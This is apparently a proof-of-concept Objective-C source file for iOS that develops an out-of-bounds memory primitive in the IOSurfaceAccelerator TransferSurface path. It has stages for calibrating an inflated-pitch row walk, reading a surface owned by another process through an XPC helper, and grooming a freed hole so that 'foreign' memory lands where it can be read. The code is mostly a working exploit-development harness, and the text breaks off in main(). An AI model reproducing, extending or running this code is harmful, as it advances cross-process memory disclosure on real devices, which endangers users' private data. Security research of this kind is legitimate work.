// poc_m2s_crossproc.m
//
// Device-side Stage 0 experiment (arm64e, iOS 27.0).
//
// Question: can our inflated-pitch row walk read a surface whose memory was
// allocated by ANOTHER process, with a bracket so a miss cannot fault?
//
//   ping : XPC round-trip to the embedded PocXPC service (plumbing only).
//
//   ctl  : in-process calibration.  V = 500x32 type-3 pitch 0x18000 (5 pages,
//          R_V = 0x18000), S = 500x32 type-3 alloc 64 MiB stamped with
//          page markers.  ONE TransferSurface(src=S, dst=V): the request maps
//          V (DEST) first and S (SRC) second, so S is first-fit immediately
//          after V's reservation and row 1 of the DST walk lands at S page 0.
//          Zero foreign data; measures the one-row landing and R_V.
//
//   xproc: cross-process.  The XPC service creates F (500x32 type-3,
//          64 MiB, stamped 0xF0000000|page) in ITS process.  It then runs
//          ONE TransferSurface(src=F, dst=V) with V's mach port: V maps first,
//          F maps immediately above it, row 1 writes into F page 0.  The
//          service checks F page 0, restamps it and reports it.  Only if the
//          landing is confirmed in F does the app run the read arm
//          TransferSurface(src=V, dst=D) and diff D row 1 against the
//          service's report.
//
// Every risky step is logged and fsynced first.  Crash-oracle only: no
// payload, no persistence, no kernel read/write.

#import <Foundation/Foundation.h>
#import <IOKit/IOKitLib.h>
#include <mach/mach.h>
#include <mach/mach_time.h>
#include <xpc/xpc.h>
#include <dispatch/dispatch.h>
#include <signal.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <errno.h>
#include <unistd.h>
#include <fcntl.h>
#include <dlfcn.h>

typedef struct __IOSurface *IOSurfaceRef;

typedef IOSurfaceRef (*ios_create_t)(CFDictionaryRef);
typedef uint32_t     (*ios_get_id_t)(IOSurfaceRef);
typedef size_t       (*ios_get_w_t)(IOSurfaceRef);
typedef size_t       (*ios_get_h_t)(IOSurfaceRef);
typedef size_t       (*ios_get_bpr_t)(IOSurfaceRef);
typedef size_t       (*ios_get_alloc_t)(IOSurfaceRef);
typedef size_t       (*ios_get_planes_t)(IOSurfaceRef);
typedef void *       (*ios_get_base_t)(IOSurfaceRef);
typedef bool         (*ios_needs_bind_t)(IOSurfaceRef);
typedef kern_return_t (*ios_bind_accel_t)(IOSurfaceRef, uint32_t, uint32_t);
typedef kern_return_t (*ios_lock_t)(IOSurfaceRef, uint32_t, void *);
typedef kern_return_t (*ios_unlock_t)(IOSurfaceRef, uint32_t, void *);
typedef mach_port_t  (*ios_machport_t)(IOSurfaceRef);

typedef struct __IOSurfaceAccelerator *IOSurfaceAcceleratorRef;
typedef uint64_t (*ia_create_t)(CFAllocatorRef, CFDictionaryRef, IOSurfaceAcceleratorRef *);
typedef uint64_t (*ia_getsvc_t)(IOSurfaceAcceleratorRef, uint32_t *, uint32_t *);
typedef int32_t (*ia_transfer_t)(IOSurfaceAcceleratorRef, IOSurfaceRef, IOSurfaceRef,
                                CFDictionaryRef, uintptr_t, uintptr_t, uintptr_t);

static ios_create_t      ios_create;
static ios_get_id_t      ios_get_id;
static ios_get_w_t       ios_get_w;
static ios_get_h_t       ios_get_h;
static ios_get_bpr_t     ios_get_bpr;
static ios_get_alloc_t   ios_get_alloc;
static ios_get_planes_t  ios_get_planes;
static ios_get_base_t    ios_get_base;
static ios_needs_bind_t  ios_needs_bind;
static ios_bind_accel_t  ios_bind_accel;
static ios_lock_t        ios_lock;
static ios_unlock_t      ios_unlock;
static ios_machport_t    ios_machport;

static ia_create_t ia_create;
static ia_getsvc_t ia_getsvc;
static ia_transfer_t ia_transfer;
static IOSurfaceAcceleratorRef gAcc;

#define PAGE 16384u
static int gTransforms;
static int gCap = 1;

// ---------------------------------------------------------------------------
// Logging: every line fsynced so the last one survives a panic.
// ---------------------------------------------------------------------------
static int gFD = -1;

static void logOpen(void) {
    NSArray<NSString *> *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,
                                                                   NSUserDomainMask, YES);
    if (docs.count == 0) return;
    NSString *p = [docs.firstObject stringByAppendingPathComponent:@"kread_m2s_crossproc.log"];
    gFD = open(p.fileSystemRepresentation, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    printf("M2S-XP log: %s fd=%d\n", p.fileSystemRepresentation, gFD);
}

static void LOG(NSString *fmt, ...) {
    va_list ap; va_start(ap, fmt);
    NSString *s = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    static uint64_t t0 = 0;
    if (!t0) t0 = mach_absolute_time();
    mach_timebase_info_data_t tb; mach_timebase_info(&tb);
    uint64_t ns = (mach_absolute_time() - t0) * tb.numer / tb.denom;
    s = [NSString stringWithFormat:@"[%6llu.%03llu] %@", ns / 1000000000ull, (ns / 1000000ull) % 1000ull, s];
    printf("%s\n", s.UTF8String);
    if (gFD < 0) return;
    NSData *d = [[s stringByAppendingString:@"\n"] dataUsingEncoding:NSUTF8StringEncoding];
    const uint8_t *b = d.bytes; size_t left = d.length;
    while (left > 0) { ssize_t n = write(gFD, b, left); if (n <= 0) break; b += n; left -= (size_t)n; }
    fsync(gFD);
}

static const char *kr_name(kern_return_t kr) {
    switch (kr) {
        case KERN_SUCCESS:          return "kIOReturnSuccess";
        case kIOReturnBadArgument:  return "kIOReturnBadArgument(0xe00002c2)";
        case kIOReturnUnsupported:  return "kIOReturnUnsupported(0xe00002c7)";
        case kIOReturnNotFound:     return "kIOReturnNotFound(0xe00002f0)";
        case kIOReturnNotPermitted: return "kIOReturnNotPermitted";
        case kIOReturnNoDevice:     return "kIOReturnNoDevice";
        default:                    return "other";
    }
}

static void onSignal(int sig) {
    LOG(@"M2S-XP! SIGNAL %d (%s) -- userspace crash oracle hit, re-raising", sig, strsignal(sig));
    signal(sig, SIG_DFL); raise(sig);
}

// ---------------------------------------------------------------------------
// Dictionary helpers
// ---------------------------------------------------------------------------
static void set_num(CFMutableDictionaryRef d, CFStringRef k, int64_t v) {
    CFNumberRef n = CFNumberCreate(kCFAllocatorDefault, kCFNumberSInt64Type, &v);
    CFDictionarySetValue(d, k, n);
    CFRelease(n);
}
static CFMutableDictionaryRef new_dict(void) {
    return CFDictionaryCreateMutable(kCFAllocatorDefault, 0,
        &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
}

// ---------------------------------------------------------------------------
// type-3 / af-5 plane builder (same as the rest of the PoC family).
// ---------------------------------------------------------------------------
static IOSurfaceRef make_plane(NSString *tag, uint32_t w, uint32_t h, uint32_t bptd,
                               uint64_t planeOffset, uint64_t allocOverride, uint64_t pitch) {
    if (!ios_create) return NULL;
    uint64_t tile = 16;
    uint64_t tilesX = (w + tile - 1) / tile;
    uint64_t tilesY = (h + tile - 1) / tile;
    uint64_t bprtd = tilesX * bptd;
    uint64_t bprh = tilesX * 8;
    uint64_t dataRegion = tilesY * bprtd;
    uint64_t hdrRegion = ((tilesY * bprh) + 127) & ~127ull;
    uint64_t planeSize = dataRegion + hdrRegion;
    uint64_t alloc = allocOverride ? allocOverride : (planeSize + 64);

    CFMutableDictionaryRef p = new_dict();
    set_num(p, CFSTR("IOSurfaceAllocSize"), (int64_t)alloc);
    set_num(p, CFSTR("IOSurfaceElementHeight"), 1);
    set_num(p, CFSTR("IOSurfaceElementWidth"), 1);
    set_num(p, CFSTR("IOSurfaceHeight"), h);
    set_num(p, CFSTR("IOSurfacePixelFormat"), 'BGRA');
    set_num(p, CFSTR("IOSurfacePixelSizeCastingAllowed"), 1);
    set_num(p, CFSTR("IOSurfaceSubsampling"), 1);
    set_num(p, CFSTR("IOSurfaceWidth"), w);

    CFMutableDictionaryRef pl = new_dict();
    set_num(pl, CFSTR("IOSurfaceAddressFormat"), 5);
    set_num(pl, CFSTR("IOSurfacePlaneBase"), 0);
    set_num(pl, CFSTR("IOSurfacePlaneBitsPerElement"), 32);
    set_num(pl, CFSTR("IOSurfacePlaneBytesPerCompressedTileHeader"), 8);
    set_num(pl, CFSTR("IOSurfacePlaneBytesPerElement"), bptd);
    set_num(pl, CFSTR("IOSurfacePlaneBytesPerRowOfCompressedTileHeaderGroups"), bprh);
    set_num(pl, CFSTR("IOSurfacePlaneBytesPerTileData"), bptd);
    set_num(pl, CFSTR("IOSurfacePlaneCompressedTileDataRegionOffset"), 0);
    set_num(pl, CFSTR("IOSurfacePlaneCompressedTileHeaderRegionOffset"), dataRegion);
    set_num(pl, CFSTR("IOSurfacePlaneCompressedTileHeight"), tile);
    set_num(pl, CFSTR("IOSurfacePlaneCompressedTileWidth"), tile);
    set_num(pl, CFSTR("IOSurfacePlaneCompressionType"), 3);
    set_num(pl, CFSTR("IOSurfacePlaneElementHeight"), tile);
    set_num(pl, CFSTR("IOSurfacePlaneElementWidth"), tile);
    set_num(pl, CFSTR("IOSurfacePlaneHeight"), h);
    set_num(pl, CFSTR("IOSurfacePlaneHeightInCompressedTiles"), tilesY);
    set_num(pl, CFSTR("IOSurfacePlaneHorizontalPixelOffsetWithinCompressedTileArray"), 0);
    set_num(pl, CFSTR("IOSurfacePlaneOffset"), (int64_t)planeOffset);
    set_num(pl, CFSTR("IOSurfacePlaneSize"), planeSize);
    set_num(pl, CFSTR("IOSurfacePlaneVerticalPixelOffsetWithinCompressedTileArray"), 0);
    set_num(pl, CFSTR("IOSurfacePlaneWidth"), w);
    set_num(pl, CFSTR("IOSurfacePlaneWidthInCompressedTiles"), tilesX);
    if (pitch) set_num(pl, CFSTR("IOSurfacePlaneBytesPerRow"), (int64_t)pitch);

    const void *one = pl;
    CFArrayRef arr = CFArrayCreate(kCFAllocatorDefault, &one, 1, &kCFTypeArrayCallBacks);
    CFDictionarySetValue(p, CFSTR("IOSurfacePlaneInfo"), arr);
    CFRelease(arr); CFRelease(pl);

    errno = 0;
    IOSurfaceRef s = ios_create(p);
    LOG(@"M2S-XP make %@ %ux%u bptd=%u planeOff=0x%llx pitch=%llu planeSize=%llu alloc=%llu -> %s errno=%d",
        tag, w, h, bptd, (unsigned long long)planeOffset, (unsigned long long)pitch,
        (unsigned long long)planeSize, (unsigned long long)alloc, s ? "OK" : "NULL", errno);
    CFRelease(p);
    return s;
}

static void describe(NSString *tag, IOSurfaceRef s) {
    if (!s) { LOG(@"M2S-XP %@ surface=NULL", tag); return; }
    size_t n = ios_get_planes ? ios_get_planes(s) : 0;
    void *base = ios_get_base ? ios_get_base(s) : NULL;
    LOG(@"M2S-XP %@ id=%u %zux%zu bpr=%zu alloc=0x%zx planes=%zu base=%p",
        tag, ios_get_id ? ios_get_id(s) : 0,
        ios_get_w ? ios_get_w(s) : 0, ios_get_h ? ios_get_h(s) : 0,
        ios_get_bpr ? ios_get_bpr(s) : 0, ios_get_alloc ? ios_get_alloc(s) : 0, n, base);
}

static void bind_surface(IOSurfaceRef s) {
    if (!s) return;
    uint32_t sid = ios_get_id ? ios_get_id(s) : 0;
    bool needs = ios_needs_bind ? ios_needs_bind(s) : false;
    LOG(@"M2S-XP bind id=%u needsBindAccel=%d", sid, (int)needs);
    if (needs && ios_bind_accel) {
        kern_return_t kr = ios_bind_accel(s, 0, 0);
        LOG(@"M2S-XP bind id=%u rc=0x%08x (%s)", sid, kr, kr_name(kr));
    }
}

static int32_t do_transfer(const char *cell, IOSurfaceRef src, IOSurfaceRef dst,
                           CFDictionaryRef opts) {
    if (!ia_transfer) { LOG(@"M2S-XP %s SKIP (no TransferSurface)", cell); return -1; }
    if (gTransforms >= gCap) { LOG(@"M2S-XP %s SKIP (transform cap %d)", cell, gCap); return -1; }
    LOG(@"M2S-XP-CALL %s TransferSurface(srcID=%u,dstID=%u,options=%s) -- risky step follows",
        cell, src && ios_get_id ? ios_get_id(src) : 0, dst && ios_get_id ? ios_get_id(dst) : 0,
        opts ? "dict" : "NULL");
    gTransforms++;
    int32_t r = ia_transfer(gAcc, src, dst, opts, 0, 0, 0);
    LOG(@"M2S-XP %s rc=0x%08x (%s)", cell, (uint32_t)r, kr_name((kern_return_t)r));
    return r;
}

// ---------------------------------------------------------------------------
// XPC client to the embedded PocXPC service.
// ---------------------------------------------------------------------------
typedef struct {
    int      got;
    int      pid;
    int      rc;
    int      landed;
    int      hasPort;
    int      hasDump;
    uint32_t id;
    uint64_t alloc;
    mach_port_t port;
    uint8_t  dump[256];
    size_t   dumpLen;
    char     text[256];
} xreply;

static xreply gRep;
static xpc_connection_t gConn;

static void xpcSetup(void) {
    if (gConn) return;
    gConn = xpc_connection_create("com.example.m2s.xpc", NULL);
    if (!gConn) { LOG(@"M2S-XP XC xpc_connection_create returned NULL"); return; }
    xpc_connection_set_event_handler(gConn, ^(xpc_object_t event) {
        const char *d = xpc_copy_description(event);
        LOG(@"M2S-XP XC connection event: %s", d ? d : "(?)");
        if (d) free((void *)d);
    });
    xpc_connection_resume(gConn);
    LOG(@"M2S-XP XC connection to com.example.m2s.xpc resumed");
}

static int xpcCall(xpc_object_t msg, int timeoutSec) {
    memset(&gRep, 0, sizeof(gRep));
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    __block int got = 0;
    xpc_connection_send_message_with_reply(gConn, msg,
        dispatch_get_global_queue(QOS_CLASS_DEFAULT, 0), ^(xpc_object_t reply) {
        if (xpc_get_type(reply) == XPC_TYPE_DICTIONARY) {
            got = 1;
            gRep.pid    = (int)xpc_dictionary_get_int64(reply, "pid");
            gRep.rc     = (int)xpc_dictionary_get_int64(reply, "rc");
            gRep.landed = (int)xpc_dictionary_get_int64(reply, "landed");
            gRep.id     = (uint32_t)xpc_dictionary_get_int64(reply, "id");
            gRep.alloc  = (uint64_t)xpc_dictionary_get_int64(reply, "alloc");
            const char *s = xpc_dictionary_get_string(reply, "pong");
            if (!s) s = xpc_dictionary_get_string(reply, "err");
            if (s) snprintf(gRep.text, sizeof(gRep.text), "%s", s);
            if (xpc_dictionary_get_value(reply, "port")) {
                gRep.port = xpc_dictionary_copy_mach_send(reply, "port");
                gRep.hasPort = (gRep.port != MACH_PORT_NULL);
            }
            size_t n = 0;
            const void *d = xpc_dictionary_get_data(reply, "dump", &n);
            if (d && n <= sizeof(gRep.dump)) {
                memcpy(gRep.dump, d, n);
                gRep.dumpLen = n;
                gRep.hasDump = 1;
            }
        } else {
            const char *d = xpc_copy_description(reply);
            LOG(@"M2S-XP XC non-dict reply (%s): %s",
                xpc_type_get_name(xpc_get_type(reply)), d ? d : "(?)");
            if (d) free((void *)d);
        }
        dispatch_semaphore_signal(sem);
    });
    long to = dispatch_semaphore_wait(sem,
        dispatch_time(DISPATCH_TIME_NOW, (int64_t)timeoutSec * NSEC_PER_SEC));
    if (to != 0) { LOG(@"M2S-XP XC timeout after %d s", timeoutSec); return 0; }
    return got;
}

static xpc_object_t xpcMsg(const char *op) {
    xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
    xpc_dictionary_set_string(msg, "cmd", "m2s");
    xpc_dictionary_set_string(msg, "op", op);
    if (gFD >= 0) xpc_dictionary_set_fd(msg, "outfd", gFD);
    return msg;
}

// ---------------------------------------------------------------------------
// Stage ping: is the embedded service reachable at all?
// ---------------------------------------------------------------------------
static void stagePing(void) {
    LOG(@"M2S-XP-PING BEGIN");
    xpcSetup();
    if (!gConn) { LOG(@"M2S-XP-PING VERDICT no XPC connection"); return; }
    xpc_object_t msg = xpcMsg("ping");
    int ok = xpcCall(msg, 10);
    LOG(@"M2S-XP-PING reply=%d svc-pid=%d text=%s", ok, gRep.pid, gRep.text);
    LOG(@"M2S-XP-PING VERDICT %s", ok ? "XPC SERVICE REACHABLE" : "XPC SERVICE UNREACHABLE");
}

// ---------------------------------------------------------------------------
// Stage ctl: in-process one-row calibration at P = R_V = 0x18000.
// ---------------------------------------------------------------------------
#define XP_W 500u
#define XP_H 32u
#define XP_BPTD 1024u
#define XP_PITCH 0x18000ull
#define XP_BIG (64ull * 1024ull * 1024ull)

static uint32_t page_marker(uint32_t tag, size_t page) {
    return tag | (uint32_t)(page & 0xffff);
}

static void stamp_pages(IOSurfaceRef s, uint32_t tag) {
    size_t alloc = ios_get_alloc ? ios_get_alloc(s) : 0;
    if (ios_lock(s, 0, NULL) != KERN_SUCCESS) return;
    uint8_t *b = (uint8_t *)ios_get_base(s);
    for (size_t p = 0; b && p < alloc / PAGE; p++) {
        uint32_t w = page_marker(tag, p);
        for (size_t i = 0; i < PAGE; i += 4) memcpy(b + p * PAGE + i, &w, 4);
    }
    ios_unlock(s, 0, NULL);
}

static void hexdump(const char *tag, const uint8_t *b, size_t n) {
    NSMutableString *m = [NSMutableString string];
    for (size_t i = 0; i + 4 <= n; i += 4) {
        uint32_t w; memcpy(&w, b + i, 4);
        [m appendFormat:@"%08x ", w];
        if (i % 32 == 28) [m appendString:@"\nM2S-XP   "];
    }
    LOG(@"M2S-XP %s %@", tag, m);
}

static void stageCtl(void) {
    LOG(@"M2S-XP-CTL BEGIN V=500x32 pitch=0x%llx (DST, first), S=500x32 alloc=0x%llx (SRC, second)",
        (unsigned long long)XP_PITCH, (unsigned long long)XP_BIG);
    IOSurfaceRef V = make_plane(@"CTL-V-pitch", XP_W, XP_H, XP_BPTD, 0, 0, XP_PITCH);
    IOSurfaceRef S = make_plane(@"CTL-S-bracket", XP_W, XP_H, XP_BPTD, 0, XP_BIG, 0);
    describe(@"CTL-V", V);
    describe(@"CTL-S", S);
    if (!V || !S) { LOG(@"M2S-XP-CTL REFUSE"); if (V) CFRelease(V); if (S) CFRelease(S); return; }
    bind_surface(V);
    bind_surface(S);

    size_t valloc = ios_get_alloc ? ios_get_alloc(V) : 0;
    if (ios_lock(V, 0, NULL) == KERN_SUCCESS) { memset(ios_get_base(V), 0x5E, valloc); ios_unlock(V, 0, NULL); }
    stamp_pages(S, 0xD0000000u);
    LOG(@"M2S-XP-CTL V 0x5E over 0x%zx; S stamped 0xD0000000|page", valloc);

    gCap = 1;
    do_transfer("ctl-T1", S, V, NULL);

    // Wait for S page 0 to change (the row-1 landing if V and S are adjacent).
    uint8_t *sb = (uint8_t *)ios_get_base(S);
    size_t last = (size_t)-1;
    for (int t = 0; t < 40; t++) {
        usleep(50000);
        if (ios_lock(S, 0, NULL) != KERN_SUCCESS) break;
        size_t changed = 0;
        for (int q = 0; q < 16; q++) {
            uint32_t w; memcpy(&w, sb + q * 4, 4);
            if (w != 0xD0000000u) changed++;
        }
        ios_unlock(S, 0, NULL);
        if (changed == last && changed > 0) { LOG(@"M2S-XP-CTL S page0 stable: %zu/16 words changed after %d ms", changed, (t + 1) * 50); break; }
        last = changed;
    }
    if (ios_lock(S, 0, NULL) == KERN_SUCCESS) {
        hexdump("CTL-S page0:", sb, 64);
        ios_unlock(S, 0, NULL);
    }
    LOG(@"M2S-XP-CTL VERDICT %s", last > 0 ? "row 1 landed in S page 0 -> R_V = 0x18000, one-row jump confirmed"
                                            : "S page 0 unchanged -> no landing observed");
    CFRelease(V); CFRelease(S);
}

// ---------------------------------------------------------------------------
// Stage xproc: the helper allocates F; the helper's request maps it above V.
// ---------------------------------------------------------------------------
static void stageXproc(void) {
    LOG(@"M2S-XP-XPROC BEGIN");
    xpcSetup();
    if (!gConn) { LOG(@"M2S-XP-XPROC VERDICT no XPC connection"); return; }

    // 1. helper creates F (its own surface, 64 MiB, stamped).
    xpc_object_t msg = xpcMsg("make");
    xpc_dictionary_set_int64(msg, "w", XP_W);
    xpc_dictionary_set_int64(msg, "h", XP_H);
    xpc_dictionary_set_int64(msg, "bptd", XP_BPTD);
    xpc_dictionary_set_int64(msg, "alloc", (int64_t)XP_BIG);
    xpc_dictionary_set_int64(msg, "marker", 0xF0000000u);
    if (!xpcCall(msg, 20)) { LOG(@"M2S-XP-XPROC helper make failed"); return; }
    LOG(@"M2S-XP-XPROC helper F id=%u alloc=0x%llx hasPort=%d", gRep.id, (unsigned long long)gRep.alloc, gRep.hasPort);
    if (!gRep.hasPort) { LOG(@"M2S-XP-XPROC no F port"); return; }

    // 2. our V (inflated pitch) and readable D.
    IOSurfaceRef V = make_plane(@"XP-V-pitch", XP_W, XP_H, XP_BPTD, 0, 0, XP_PITCH);
    IOSurfaceRef D = make_plane(@"XP-D-readable", XP_W, XP_H, XP_BPTD, 0, XP_BIG, 0);
    describe(@"XP-V", V);
    describe(@"XP-D", D);
    if (!V || !D) { LOG(@"M2S-XP-XPROC REFUSE"); if (V) CFRelease(V); if (D) CFRelease(D); return; }
    bind_surface(V);
    bind_surface(D);
    size_t valloc = ios_get_alloc ? ios_get_alloc(V) : 0;
    size_t dalloc = ios_get_alloc ? ios_get_alloc(D) : 0;
    if (ios_lock(V, 0, NULL) == KERN_SUCCESS) { memset(ios_get_base(V), 0x5E, valloc); ios_unlock(V, 0, NULL); }
    if (ios_lock(D, 0, NULL) == KERN_SUCCESS) { memset(ios_get_base(D), 0xCC, dalloc); ios_unlock(D, 0, NULL); }
    LOG(@"M2S-XP-XPROC V 0x5E; D 0xCC over 0x%zx", dalloc);

    // 3. helper: T1 = src(F) dst(V) -> maps V then F; row 1 writes F page 0.
    mach_port_t vp = ios_machport ? ios_machport(V) : MACH_PORT_NULL;
    if (vp == MACH_PORT_NULL) { LOG(@"M2S-XP-XPROC no V mach port"); CFRelease(V); CFRelease(D); return; }
    xpc_object_t m2 = xpcMsg("map_after");
    xpc_dictionary_set_mach_send(m2, "port", vp);
    int got = xpcCall(m2, 25);
    mach_port_deallocate(mach_task_self(), vp);
    LOG(@"M2S-XP-XPROC helper map_after reply=%d rc=0x%08x landed=%d dumpLen=%zu",
        got, gRep.rc, gRep.landed, gRep.dumpLen);
    if (gRep.hasDump) hexdump("XPROC helper F page0 (restamped):", gRep.dump, 64);
    uint8_t helperDump[256];
    size_t helperLen = gRep.dumpLen;
    memcpy(helperDump, gRep.dump, helperLen);

    if (!gRep.landed) {
        LOG(@"M2S-XP-XPROC ABORT: the write arm did not land in F page 0 - no read issued");
        CFRelease(V); CFRelease(D);
        return;
    }

    // 4. read arm: src(V) dst(D). V is a cache hit; row 1 reads F page 0.
    gCap = 1;
    do_transfer("xp-T2-read", V, D, NULL);

    // 5. wait for D row 1 (offset tilesX*bptd = 0x8000) to settle, then dump.
    size_t row1 = (size_t)XP_BPTD * (XP_W / 16);
    uint8_t *db = (uint8_t *)ios_get_base(D);
    size_t last = (size_t)-1;
    for (int t = 0; t < 40; t++) {
        usleep(50000);
        if (ios_lock(D, 0, NULL) != KERN_SUCCESS) break;
        size_t changed = 0;
        for (size_t i = 0; i < 256; i++) if (db[row1 + i] != 0xCC) changed++;
        ios_unlock(D, 0, NULL);
        if (changed == last && changed > 0) { LOG(@"M2S-XP-XPROC D row1 stable: %zu/256 bytes changed after %d ms", changed, (t + 1) * 50); break; }
        last = changed;
    }
    if (ios_lock(D, 0, NULL) == KERN_SUCCESS) {
        hexdump("XPROC D row0 (V's own):", db, 64);
        hexdump("XPROC D row1 (landing):", db + row1, 64);
        ios_unlock(D, 0, NULL);
    }
    size_t match = 0;
    for (size_t i = 0; i + 4 <= helperLen && i + 4 <= 64; i += 4) {
        uint32_t a, b;
        memcpy(&a, helperDump + i, 4);
        memcpy(&b, db + row1 + i, 4);
        if (a == b && a != 0xCCCCCCCCu) match++;
    }
    LOG(@"M2S-XP-XPROC row1 words matching helper F dump: %zu/16", match);
    LOG(@"M2S-XP-XPROC VERDICT %s",
        match > 0 ? "READ ARM DELIVERED THE HELPER PROCESS SURFACE INTO OUR DST"
                  : (last > 0 ? "D row1 changed but does not match the helper dump"
                              : "D row1 unchanged"));
    CFRelease(V); CFRelease(D);
}

// ---------------------------------------------------------------------------
// Stage reuse: the bracket probe with a controlled hole.
//
//   V warmed by S0 (one request: V maps first, S0 second -> row 1 = S0 page 0)
//   S0 freed            -> its reservation is the hole right above V
//   [sleep]             -> system M2Scaler clients may allocate into the hole
//   S1 allocated        -> bracket: takes the hole if it is still free
//   read arm src=V dst=D: row 1 reads the hole's first page:
//        S1 marker   -> hole was free, bracket works (calibration)
//        other words -> a foreign allocation sat in the hole (the prize)
//        D sentinel  -> D (the huge DST) took the hole (also safe)
// ---------------------------------------------------------------------------
static uint64_t gReuseUs = 200000;

static void stamp_pages_n(IOSurfaceRef s, uint32_t tag, size_t maxPages) {
    size_t alloc = ios_get_alloc ? ios_get_alloc(s) : 0;
    if (ios_lock(s, 0, NULL) != KERN_SUCCESS) return;
    uint8_t *b = (uint8_t *)ios_get_base(s);
    size_t pages = alloc / PAGE;
    if (maxPages && pages > maxPages) pages = maxPages;
    for (size_t p = 0; b && p < pages; p++) {
        uint32_t w = page_marker(tag, p);
        for (size_t i = 0; i < PAGE; i += 4) memcpy(b + p * PAGE + i, &w, 4);
    }
    ios_unlock(s, 0, NULL);
}

static void stageReuse(void) {
    LOG(@"M2S-XP-REUSE BEGIN V=500x32 pitch=0x%llx S0=64MiB S1=64MiB D=64MiB(planeOff=0x4000) sleep=%llu us",
        (unsigned long long)XP_PITCH, (unsigned long long)gReuseUs);
    IOSurfaceRef V  = make_plane(@"RU-V-pitch", XP_W, XP_H, XP_BPTD, 0, 0, XP_PITCH);
    IOSurfaceRef S0 = make_plane(@"RU-S0-warm", XP_W, XP_H, XP_BPTD, 0, XP_BIG, 0);
    IOSurfaceRef D  = make_plane(@"RU-D-readable", XP_W, XP_H, XP_BPTD, 0x4000, XP_BIG, 0);
    describe(@"RU-V", V); describe(@"RU-S0", S0); describe(@"RU-D", D);
    if (!V || !S0 || !D) { LOG(@"M2S-XP-REUSE REFUSE"); if (V) CFRelease(V); if (S0) CFRelease(S0); if (D) CFRelease(D); return; }
    bind_surface(V); bind_surface(S0); bind_surface(D);

    size_t valloc = ios_get_alloc ? ios_get_alloc(V) : 0;
    size_t dalloc = ios_get_alloc ? ios_get_alloc(D) : 0;
    if (ios_lock(V, 0, NULL) == KERN_SUCCESS) { memset(ios_get_base(V), 0x5E, valloc); ios_unlock(V, 0, NULL); }
    if (ios_lock(D, 0, NULL) == KERN_SUCCESS) { memset(ios_get_base(D), 0xCC, dalloc); ios_unlock(D, 0, NULL); }
    stamp_pages(S0, 0xE0000000u);
    LOG(@"M2S-XP-REUSE V 0x5E; S0 0xE0000000|page; D 0xCC");

    gCap = 1;
    do_transfer("ru-T0-warm", S0, V, NULL);

    // confirm the warm landed in S0 page 0
    uint8_t *s0b = (uint8_t *)ios_get_base(S0);
    size_t last = (size_t)-1;
    for (int t = 0; t < 30; t++) {
        usleep(50000);
        if (ios_lock(S0, 0, NULL) != KERN_SUCCESS) break;
        size_t changed = 0;
        for (int q = 0; q < 16; q++) { uint32_t w; memcpy(&w, s0b + q * 4, 4); if (w != 0xE0000000u) changed++; }
        ios_unlock(S0, 0, NULL);
        if (changed == last && changed > 0) { LOG(@"M2S-XP-REUSE S0 page0 stable: %zu/16 changed after %d ms", changed, (t + 1) * 50); break; }
        last = changed;
    }
    if (last == 0) { LOG(@"M2S-XP-REUSE ABORT: warm did not land in S0 page 0"); CFRelease(V); CFRelease(S0); CFRelease(D); return; }

    LOG(@"M2S-XP-REUSE freeing S0 (hole right above V) -- risky step follows");
    CFRelease(S0);
    usleep((useconds_t)gReuseUs);

    IOSurfaceRef S1 = make_plane(@"RU-S1-bracket", XP_W, XP_H, XP_BPTD, 0, XP_BIG, 0);
    if (!S1) { LOG(@"M2S-XP-REUSE REFUSE S1"); CFRelease(V); CFRelease(D); return; }
    bind_surface(S1);
    stamp_pages_n(S1, 0xD1000000u, 32);   // page 0 is what we need; keep this fast
    LOG(@"M2S-XP-REUSE S1 allocated + first 32 pages stamped 0xD1000000|page");

    gCap = 2;
    do_transfer("ru-T1-read", V, D, NULL);

    size_t row1 = 0x4000u + (size_t)XP_BPTD * (XP_W / 16);
    uint8_t *db = (uint8_t *)ios_get_base(D);
    last = (size_t)-1;
    for (int t = 0; t < 40; t++) {
        usleep(50000);
        if (ios_lock(D, 0, NULL) != KERN_SUCCESS) break;
        size_t changed = 0;
        for (size_t i = 0; i < 256; i++) if (db[row1 + i] != 0xCC) changed++;
        ios_unlock(D, 0, NULL);
        if (changed == last && changed > 0) { LOG(@"M2S-XP-REUSE D row1 stable: %zu/256 changed after %d ms", changed, (t + 1) * 50); break; }
        last = changed;
    }
    size_t nS1 = 0, nD = 0, nS0 = 0, nMag = 0, nOther = 0;
    if (ios_lock(D, 0, NULL) == KERN_SUCCESS) {
        hexdump("REUSE D alloc page0 (before plane; 0xCC if D untouched):", db, 32);
        hexdump("REUSE D row0 (V own):", db + 0x4000, 32);
        hexdump("REUSE D row1 (hole):", db + row1, 64);
        for (int q = 0; q < 16; q++) {
            uint32_t w; memcpy(&w, db + row1 + q * 4, 4);
            if ((w & 0xffff0000u) == 0xD1000000u) nS1++;
            else if (w == 0xCCCCCCCCu) nD++;
            else if ((w & 0xffff0000u) == 0xE0000000u) nS0++;
            else if (w == 0xffff00ffu) nMag++;
            else nOther++;
        }
        ios_unlock(D, 0, NULL);
    }
    LOG(@"M2S-XP-REUSE row1 words: S1=%zu D-page0(0xCC)=%zu S0-stale=%zu magenta=%zu other=%zu",
        nS1, nD, nS0, nMag, nOther);
    LOG(@"M2S-XP-REUSE VERDICT %s",
        nS1 ? "hole reused by the bracket S1 (calibration: free+realloc works)"
            : (nD ? "row 1 is D's untouched page 0 -> the DST took the hole (safe bracket)"
                  : (nOther || nMag ? "row 1 is neither ours nor D -> a foreign mapping held the hole (see dump)"
                                    : (nS0 ? "row 1 is stale S0 content" : "row 1 unchanged"))));
    CFRelease(S1); CFRelease(V); CFRelease(D);
}

// ---------------------------------------------------------------------------
int main(int argc, char **argv) {
    @autoreleasepool {
        NSMutableArray<NSString *> *stages = [NSMutableArray array];
        for (int i = 1; i < argc; i++) {
            if (!argv[i]) continue;
            if (strcmp(argv[i], "ping") == 0 || strcmp(argv[i], "ctl") == 0 ||
                strcmp(argv[i], "reuse") == 0 || strcmp(argv[i], "xproc") == 0)
                [stages addObject:[NSString stringWithUTF8String:argv[i]]];
